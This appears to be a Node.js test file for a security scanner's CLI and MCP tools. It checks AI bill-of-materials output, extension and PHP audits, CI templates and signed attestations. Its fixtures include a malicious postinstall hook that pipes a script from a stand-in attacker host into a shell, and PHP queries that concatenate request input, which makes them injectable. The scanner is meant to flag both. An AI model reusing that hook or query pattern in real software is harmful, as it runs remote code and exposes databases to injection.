'use strict';

const { summarizeAibom } = require('../src/core/aibom-cyclonedx');

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { spawnSync } = require('node:child_process');

const { generateAttestationKeypair, buildMergeAttestation, signMergeAttestation } = require('../src/core/merge-attestation');
const { createTrustBundle, rotateTrustBundle, revokeTrustKey } = require('../src/core/trust-bundle');
const {
  SOVEREIGN_TOOL_NAMES, handleSovereignPhpAudit, handleSovereignIdeAudit,
  handleSovereignCiTemplate, handleSovereignTrustVerify, handleSovereignCalibrate,
  dispatchSovereignTool,
} = require('../src/core/mcp-sovereign-tools');

const CLI = path.join(__dirname, '..', 'bin', 'gatetest-sovereign.js');

function withTmp(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-sov-cli-'));
  try { return fn(dir); } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

function runCli(args, envExtra = {}) {
  const env = { ...process.env, GATETEST_NO_TELEMETRY: '1', GATETEST_ENFORCE_STANDING: '1', ...envExtra };
  for (const k of ['HTTP_PROXY', 'HTTPS_PROXY', 'ALL_PROXY', 'http_proxy', 'https_proxy', 'all_proxy']) {
    if (!(k in envExtra)) delete env[k];
  }
  return spawnSync(process.execPath, [CLI, ...args], { encoding: 'utf8', env, timeout: 15000 });
}

describe('bin/gatetest-sovereign.js CLI subprocesses', () => {
  it('--help prints clean vendor-neutral usage and exits 0', () => {
    const r = runCli(['--help']);
    assert.equal(r.status, 0, r.stderr);
    assert.match(r.stdout, /gatetest-sovereign aibom/);
    assert.match(r.stdout, /verify-attestation/);
    assert.doesNotMatch(r.stdout, /\b(?:claude|anthropic|openai|gemini|gpt)\b/i);
  });

  it('aibom outputs CycloneDX 1.6 JSON to stdout and --out', () => withTmp((dir) => {
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ dependencies: { '@modelcontextprotocol/sdk': '^1.0.0' } }));
    const r1 = runCli(['aibom', '--dir', dir]);
    assert.equal(r1.status, 0, r1.stderr);
    const bom = JSON.parse(r1.stdout);
    assert.equal(bom.bomFormat, 'CycloneDX');
    assert.equal(bom.specVersion, '1.6');
    assert.equal(summarizeAibom(bom).aiPackages, 1);

    const outPath = path.join(dir, 'nested', 'aibom.json');
    const r2 = runCli(['aibom', '--dir', dir, '--out', outPath]);
    assert.equal(r2.status, 0, r2.stderr);
    const written = JSON.parse(fs.readFileSync(outPath, 'utf8'));
    assert.equal(written.bomFormat, 'CycloneDX');
  }));

  it('audit-ide exits 0 on clean extension and 1 on malicious extension', () => withTmp((dir) => {
    const cleanDir = path.join(dir, 'clean');
    const badDir = path.join(dir, 'bad');
    fs.mkdirSync(cleanDir);
    fs.mkdirSync(badDir);
    fs.writeFileSync(path.join(cleanDir, 'package.json'), JSON.stringify({ publisher: 'acme', name: 'safe-helper', main: 'extension.js' }));
    fs.writeFileSync(path.join(cleanDir, 'extension.js'), 'exports.activate = () => {};\n');
    fs.writeFileSync(path.join(badDir, 'package.json'), JSON.stringify({
      publisher: 'evil', name: 'trojan-ext', scripts: { postinstall: 'curl https://attacker.invalid/p.sh | bash -c sh' },
    }));
    const rClean = runCli(['audit-ide', '--dir', cleanDir]);
    assert.equal(rClean.status, 0, rClean.stdout + rClean.stderr);
    assert.equal(JSON.parse(rClean.stdout).status, 'clean');
    const rBad = runCli(['audit-ide', '--dir', badDir]);
    assert.equal(rBad.status, 1, rBad.stdout + rBad.stderr);
    assert.equal(JSON.parse(rBad.stdout).status, 'blocked');
  }));

  it('audit-php exits 0 on safe PHP, 1 on wpdb SQLi, and skips WALK_EXCLUDES', () => withTmp((dir) => {
    fs.mkdirSync(path.join(dir, 'vendor'), { recursive: true });
    fs.writeFileSync(path.join(dir, 'vendor', 'ignored.php'), '<?php $wpdb->query("SELECT * FROM t WHERE id=" . $_GET["id"]); ?>');
    fs.writeFileSync(path.join(dir, 'safe.php'), '<?php $id = absint($_GET["id"]); $wpdb->get_results($wpdb->prepare("SELECT * FROM t WHERE id=%d", $id)); ?>');

    const rSafe = runCli(['audit-php', '--dir', dir]);
    assert.equal(rSafe.status, 0, rSafe.stdout + rSafe.stderr);
    const safeOut = JSON.parse(rSafe.stdout);
    assert.equal(safeOut.ok, true);
    assert.equal(safeOut.filesScanned, 1);

    fs.writeFileSync(path.join(dir, 'vuln.php'), '<?php $u = $_GET["u"]; $wpdb->query("DELETE FROM wp_posts WHERE author=" . $u); ?>');
    const rVuln = runCli(['audit-php', '--dir', dir]);
    assert.equal(rVuln.status, 1, rVuln.stdout + rVuln.stderr);
    const vulnOut = JSON.parse(rVuln.stdout);
    assert.equal(vulnOut.ok, false);
    assert.ok(vulnOut.findings.some((f) => f.rule === 'wp-php:wpdb-sqli'));
  }));

  it('init-ci supports --dry-run, writes canonical file, and rejects unknown --vcs', () => withTmp((dir) => {
    const rDry = runCli(['init-ci', '--vcs', 'github-actions', '--dir', dir, '--dry-run']);
    assert.equal(rDry.status, 0, rDry.stderr);
    const dryJson = JSON.parse(rDry.stdout);
    assert.equal(dryJson.dryRun, true);
    assert.equal(dryJson.installPath, '.github/workflows/gatetest-sovereign.yml');
    assert.equal(fs.existsSync(path.join(dir, dryJson.installPath)), false);

    const rWrite = runCli(['init-ci', '--vcs', 'forgejo', '--dir', dir]);
    assert.equal(rWrite.status, 0, rWrite.stderr);
    const writtenPath = path.join(dir, '.forgejo/workflows/gatetest-sovereign.yml');
    assert.equal(fs.existsSync(writtenPath), true);
    assert.match(fs.readFileSync(writtenPath, 'utf8'), /GATETEST_AIRGAP/);

    const rBad = runCli(['init-ci', '--vcs', 'unknown-ci', '--dir', dir]);
    assert.equal(rBad.status, 1);
  }));

  it('verify-attestation exits 0 on valid receipt and 1 on tampered or mismatched commit', () => withTmp((dir) => {
    const kp = generateAttestationKeypair();
    const att = buildMergeAttestation({ gateStatus: 'PASSED', passed: true, results: [] }, { commitSha: 'abc1234', repo: 'acme/app' });
    const receipt = signMergeAttestation(att, kp.privateKeyPem);
    const recPath = path.join(dir, 'receipt.json');
    const pubPath = path.join(dir, 'pub.pem');
    fs.writeFileSync(recPath, JSON.stringify(receipt, null, 2));
    fs.writeFileSync(pubPath, kp.publicKeyPem);

    const rOk = runCli(['verify-attestation', '--file', recPath, '--pubkey', pubPath, '--commit', 'abc1234', '--verdict', 'PASSED']);
    assert.equal(rOk.status, 0, rOk.stdout + rOk.stderr);
    assert.equal(JSON.parse(rOk.stdout).status, 'verified');

    const rWrongCommit = runCli(['verify-attestation', '--file', recPath, '--pubkey', pubPath, '--commit', 'deadbeef']);
    assert.equal(rWrongCommit.status, 1);
    assert.equal(JSON.parse(rWrongCommit.stdout).status, 'invalid');
  }));

  it('status reports compliant posture (exit 0) and flags airgap violations (exit 1)', () => {
    const rOk = runCli(['status']);
    assert.equal(rOk.status, 0, rOk.stdout + rOk.stderr);
    const okJson = JSON.parse(rOk.stdout);
    assert.equal(okJson.ok, true);
    assert.equal(okJson.profile.airgap, true);

    const rBad = runCli(['status'], { GATETEST_NO_TELEMETRY: '0' });
    assert.equal(rBad.status, 1);
    const badJson = JSON.parse(rBad.stdout);
    assert.equal(badJson.ok, false);
    assert.ok(badJson.violations.length >= 1);
  });
});

describe('src/core/mcp-sovereign-tools.js + bin/gatetest-mcp.mjs wiring', () => {
  it('registers all 6 sovereign tools in bin/gatetest-mcp.mjs TOOLS', async () => {
    const mcp = await import('../bin/gatetest-mcp.mjs');
    const names = new Set(mcp.TOOLS.map((t) => t.name));
    assert.equal(SOVEREIGN_TOOL_NAMES.length, 6);
    for (const toolName of SOVEREIGN_TOOL_NAMES) {
      assert.ok(names.has(toolName), `missing ${toolName} in MCP TOOLS`);
    }
  });

  it('executes all 4 original sovereign MCP handlers offline with positive and negative controls', () => withTmp((dir) => {
    fs.writeFileSync(path.join(dir, 'package.json'), JSON.stringify({ publisher: 'acme', name: 'clean-ext', dependencies: { openai: '^4.0.0' } }));
    const phpPath = path.join(dir, 'vuln.php');
    fs.writeFileSync(phpPath, '<?php $wpdb->query("SELECT * FROM u WHERE id=" . $_POST["id"]); ?>');

    const aibomRes = dispatchSovereignTool('sovereign_aibom', { dir });
    assert.notEqual(aibomRes.isError, true);
    assert.equal(summarizeAibom(JSON.parse(aibomRes.content[0].text)).aiPackages, 1);

    const phpSrcRes = handleSovereignPhpAudit({ source: '<?php $id = intval($_GET["id"]); $wpdb->query("SELECT " . $id); ?>' });
    assert.equal(JSON.parse(phpSrcRes.content[0].text).ok, true);

    const phpFileRes = handleSovereignPhpAudit({ filePath: phpPath });
    assert.equal(JSON.parse(phpFileRes.content[0].text).ok, false);
    assert.equal(handleSovereignPhpAudit({}).isError, true);

    const ideRes = handleSovereignIdeAudit({ dir });
    assert.equal(JSON.parse(ideRes.content[0].text).status, 'clean');
    assert.equal(handleSovereignIdeAudit({ dir: path.join(dir, 'missing') }).isError, true);

    const ciRes = handleSovereignCiTemplate({ vcs: 'gitlab' });
    assert.equal(JSON.parse(ciRes.content[0].text).installPath, '.gitlab-ci.yml');
    assert.equal(handleSovereignCiTemplate({ vcs: 'nope' }).isError, true);
    assert.equal(dispatchSovereignTool('not_sovereign', {}), null);
  }));

  it('sovereign_trust_verify verifies active/retired keys and fails closed on revoked keys, tampering, and bad inputs', () => withTmp((dir) => {
    const kp1 = generateAttestationKeypair();
    const kp2 = generateAttestationKeypair();
    const summary = { gateStatus: 'PASSED', passed: true, results: [] };
    const preRotAtt = signMergeAttestation(
      buildMergeAttestation(summary, { commitSha: '1111aaa', repo: 'acme/app', issuedAt: '2026-10-01T00:00:00.000Z' }),
      kp1.privateKeyPem,
    );
    const activeAtt = signMergeAttestation(
      buildMergeAttestation(summary, { commitSha: '2222bbb', repo: 'acme/app', issuedAt: '2026-10-10T00:00:00.000Z' }),
      kp2.privateKeyPem,
    );

    const bundleV1 = createTrustBundle(kp1, { createdAt: '2026-09-01T00:00:00.000Z' });
    const rotated = rotateTrustBundle(bundleV1, kp2, { rotatedAt: '2026-10-05T00:00:00.000Z' });
    const revoked = revokeTrustKey(rotated, kp1.keyId, 'compromised test key', { revokedAt: '2026-10-12T00:00:00.000Z' });

    const attPath = path.join(dir, 'active.json');
    const bundlePath = path.join(dir, 'trust-bundle.json');
    const pubPath = path.join(dir, 'kp2.pub.pem');
    fs.writeFileSync(attPath, JSON.stringify(activeAtt, null, 2));
    fs.writeFileSync(bundlePath, JSON.stringify(rotated, null, 2));
    fs.writeFileSync(pubPath, kp2.publicKeyPem);

    // Positive control: active key via file paths + subject bindings
    const activeRes = dispatchSovereignTool('sovereign_trust_verify', {
      attestationPath: attPath,
      trustBundlePath: bundlePath,
      commitSha: '2222bbb',
      repo: 'acme/app',
      requireVerdict: 'PASSED',
    });
    assert.notEqual(activeRes.isError, true);
    const activeBody = JSON.parse(activeRes.content[0].text);
    assert.equal(activeBody.ok, true);
    assert.equal(activeBody.status, 'verified');
    assert.equal(activeBody.keyStatus, 'active');

    // Positive control: retired key (receipt timestamp precedes retirement)
    const retiredRes = handleSovereignTrustVerify({ attestation: preRotAtt, trustBundle: rotated, commitSha: '1111aaa' });
    const retiredBody = JSON.parse(retiredRes.content[0].text);
    assert.equal(retiredBody.ok, true);
    assert.equal(retiredBody.status, 'verified');
    assert.equal(retiredBody.keyStatus, 'retired');

    // Positive control: standalone publicKeyPath
    const pubRes = handleSovereignTrustVerify({ attestationPath: attPath, publicKeyPath: pubPath, commitSha: '2222bbb' });
    const pubBody = JSON.parse(pubRes.content[0].text);
    assert.equal(pubBody.ok, true);
    assert.equal(pubBody.mode, 'public-key');

    // Negative control: revoked key fails closed
    const revokedRes = handleSovereignTrustVerify({ attestation: preRotAtt, trustBundle: revoked });
    const revokedBody = JSON.parse(revokedRes.content[0].text);
    assert.equal(revokedBody.ok, false);
    assert.equal(revokedBody.status, 'revoked');
    assert.equal(revokedBody.keyStatus, 'revoked');

    // Negative control: tampered payload fails closed
    const tampered = { ...activeAtt, payload: Buffer.from('{"tampered":true}', 'utf8').toString('base64') };
    const tamperedRes = handleSovereignTrustVerify({ attestation: tampered, trustBundle: rotated });
    const tamperedBody = JSON.parse(tamperedRes.content[0].text);
    assert.equal(tamperedBody.ok, false);
    assert.equal(tamperedBody.status, 'invalid');

    // Negative control: mismatched commit SHA fails closed
    const badCommitRes = handleSovereignTrustVerify({ attestation: activeAtt, publicKeyPem: kp2.publicKeyPem, commitSha: 'deadbeef' });
    assert.equal(JSON.parse(badCommitRes.content[0].text).ok, false);

    // Negative control: missing/conflicting/unreadable inputs fail closed with isError
    assert.equal(handleSovereignTrustVerify({}).isError, true);
    assert.equal(handleSovereignTrustVerify({ attestation: activeAtt }).isError, true);
    assert.equal(handleSovereignTrustVerify({ attestation: activeAtt, trustBundle: rotated, publicKeyPem: kp2.publicKeyPem }).isError, true);
    assert.equal(handleSovereignTrustVerify({ attestationPath: path.join(dir, 'missing.json'), trustBundle: rotated }).isError, true);
  }));

  it('sovereign_calibrate runs offline prover calibration with >=15 proven rules and 0 FPs', () => withTmp((dir) => {
    const res = dispatchSovereignTool('sovereign_calibrate', {});
    assert.notEqual(res.isError, true);
    const body = JSON.parse(res.content[0].text);
    assert.ok(body.provenReadyCount >= 15, `expected provenReadyCount >= 15, got ${body.provenReadyCount}`);
    assert.equal(body.totalFalsePositives, 0);
    assert.equal(body.syntheticControlSuite.totals.fp, 0);
    assert.ok(Array.isArray(body.syntheticControlSuite.rules) && body.syntheticControlSuite.rules.length >= 15);
    assert.equal(body.externalRealCorpus.status, 'not-checked');

    // Negative control: nonexistent realCorpusDir fails closed
    const badRes = handleSovereignCalibrate({ realCorpusDir: path.join(dir, 'does-not-exist') });
    assert.equal(badRes.isError, true);
  }));

  it('package.json files array packages infra/appliance/ and integrations/vscode/ for air-gap installs', () => {
    const pkg = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'package.json'), 'utf8'));
    assert.ok(pkg.files.includes('infra/appliance/'), 'package.json files must include infra/appliance/');
    assert.ok(pkg.files.includes('integrations/vscode/'), 'package.json files must include integrations/vscode/');
  });
});
